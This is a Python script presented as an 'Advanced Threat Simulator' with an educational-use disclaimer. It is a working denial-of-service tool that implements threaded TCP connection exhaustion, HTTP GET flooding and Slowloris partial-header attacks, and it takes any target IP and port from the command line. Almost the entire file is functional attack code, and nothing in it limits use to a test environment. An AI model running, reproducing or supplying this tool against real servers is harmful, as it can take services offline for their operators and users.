import socket
import threading
import time
import random
import sys
import argparse
import requests

# ANSI Colors for CLI
class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'

def print_banner():
    print(f"{Colors.FAIL}{Colors.BOLD}")
    print(r"""
   ▄▄▄       ██████  ▄▄▄▄    ▄▄▄       ▄▄▄▄    ██   ██ 
  █    █    █▀    ▀  █   ▀  █    █    █   ▀    █  █  
  █    █    █        █      █    █    █        █▄█   
  ██████    █        █      ██████    █        █  █  
  █    █    █▄    ▄  █▄▄▄   █    █    █▄▄▄   █    █ 
  █    █     ▀▀▀▀▀   ▀▀▀▀   █    █     ▀▀▀▀    █    █ 
                                                     
      ADVANCED THREAT SIMULATOR v2.0
      (For Educational & Testing Purposes Only)
    """)
    print(f"{Colors.ENDC}")

# --- Attack Vectors ---

def attack_tcp_flood(target_ip, target_port, stop_event):
    """
    Opens raw TCP sockets and keeps them open to simulate connection exhaustion.
    """
    while not stop_event.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            result = s.connect_ex((target_ip, target_port))
            if result == 0:
                # print(f"{Colors.GREEN}[+] TCP Connection Established -> {target_ip}:{target_port}{Colors.ENDC}")
                time.sleep(15) # Hold connection
                s.close()
            else:
               pass
        except Exception:
            pass
        time.sleep(0.01)

def attack_http_flood(target_ip, target_port, stop_event):
    """
    Sends rapid HTTP GET requests to overwhelm the web server.
    """
    url = f"http://{target_ip}:{target_port}"
    while not stop_event.is_set():
        try:
            response = requests.get(url, timeout=1)
            # print(f"{Colors.BLUE}[*] HTTP GET {url} -> {response.status_code}{Colors.ENDC}")
        except requests.exceptions.ConnectionError:
            print(f"{Colors.FAIL}[!] Connection Refused (Target might be down or blocking us){Colors.ENDC}")
            time.sleep(1)
        except Exception:
            pass

def attack_slowloris(target_ip, target_port, stop_event):
    """
    Slowloris: Opens connections and sends partial headers to keep them open.
    """
    list_of_sockets = []
    
    # Fill sockets
    for _ in range(50):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((target_ip, target_port))
            
            s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode("utf-8"))
            s.send("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3\r\n".encode("utf-8"))
            s.send("Accept-language: en-US,en,q=0.5\r\n".encode("utf-8"))
            
            list_of_sockets.append(s)
        except socket.error:
            break
            
    while not stop_event.is_set():
        # Keep alive
        for s in list(list_of_sockets):
            try:
                s.send("X-a: {}\r\n".format(random.randint(1, 5000)).encode("utf-8"))
            except socket.error:
                list_of_sockets.remove(s)
        
        # Replenish
        diff = 50 - len(list_of_sockets)
        if diff > 0:
             # print(f"{Colors.WARNING}[~] Slowloris: Replenishing {diff} sockets...{Colors.ENDC}")
             for _ in range(diff):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((target_ip, target_port))
                    s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode("utf-8"))
                    s.send("User-Agent: ...\r\n".encode("utf-8"))
                    list_of_sockets.append(s)
                except:
                    pass
        
        time.sleep(5) # Slow wait

# --- Main Driver ---

def main():
    print_banner()
    
    parser = argparse.ArgumentParser(description="Cyber Defense Test Tool")
    parser.add_argument("--target", default="127.0.0.1", help="Target IP (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=8000, help="Target Port (default: 8000)")
    parser.add_argument("--mode", choices=["tcp", "http", "slowloris", "mixed"], default="tcp", help="Attack Mode")
    parser.add_argument("--threads", type=int, default=50, help="Number of threads (intensity)")
    parser.add_argument("--duration", type=int, default=30, help="Duration in seconds")
    
    args = parser.parse_args()
    
    print(f"{Colors.BOLD}🎯 TARGET: {args.target}:{args.port}")
    print(f"🔥 MODE: {args.mode.upper()}")
    print(f"⚡ INTENSITY: {args.threads} Threads")
    print(f"⏱️ DURATION: {args.duration}s{Colors.ENDC}")
    print("-" * 40)
    
    time.sleep(1)
    
    stop_event = threading.Event()
    threads = []
    
    # Select Attack Function
    target_func = attack_tcp_flood
    if args.mode == "http":
        target_func = attack_http_flood
    elif args.mode == "slowloris":
        target_func = attack_slowloris
    
    print(f"{Colors.FAIL}🚀 LAUNCHING ATTACK...{Colors.ENDC}")
    
    # Mixed Mode
    if args.mode == "mixed":
        for i in range(args.threads):
            t1 = threading.Thread(target=attack_tcp_flood, args=(args.target, args.port, stop_event))
            t2 = threading.Thread(target=attack_http_flood, args=(args.target, args.port, stop_event))
            t1.daemon = True
            t2.daemon = True
            t1.start()
            t2.start()
            threads.append(t1)
            threads.append(t2)
    else:
        for i in range(args.threads):
            t = threading.Thread(target=target_func, args=(args.target, args.port, stop_event))
            t.daemon = True # Kill when main dies
            t.start()
            threads.append(t)
            
    # Monitor
    start_time = time.time()
    try:
        while time.time() - start_time < args.duration:
            elapsed = int(time.time() - start_time)
            remaining = args.duration - elapsed
            sys.stdout.write(f"\r⏳ Attack Running... Time Remaining: {remaining}s ")
            sys.stdout.flush()
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] User Interrupted.")
    
    print("\n🛑 Stopping Attack...")
    stop_event.set()
    time.sleep(2)
    print(f"{Colors.GREEN}✅ Attack Finished.{Colors.ENDC}")

if __name__ == "__main__":
    main()
